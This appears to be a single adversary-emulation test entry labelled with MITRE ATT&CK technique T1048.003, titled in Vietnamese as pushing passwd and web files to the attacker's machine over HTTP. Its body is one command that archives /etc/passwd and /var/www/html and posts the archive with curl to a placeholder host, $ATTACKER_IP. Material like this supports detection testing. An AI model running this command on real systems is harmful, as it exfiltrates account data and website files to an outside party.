# id: T1048.003-exfil-http
# attack: T1048.003
# tactic: exfiltration
# name: Đẩy dữ liệu (passwd + file web) ra máy attacker qua HTTP POST
# executor: victim-user
tar czf - /etc/passwd /var/www/html 2>/dev/null | curl -s -o /dev/null -X POST --data-binary @- "http://$ATTACKER_IP:8000/upload" || true
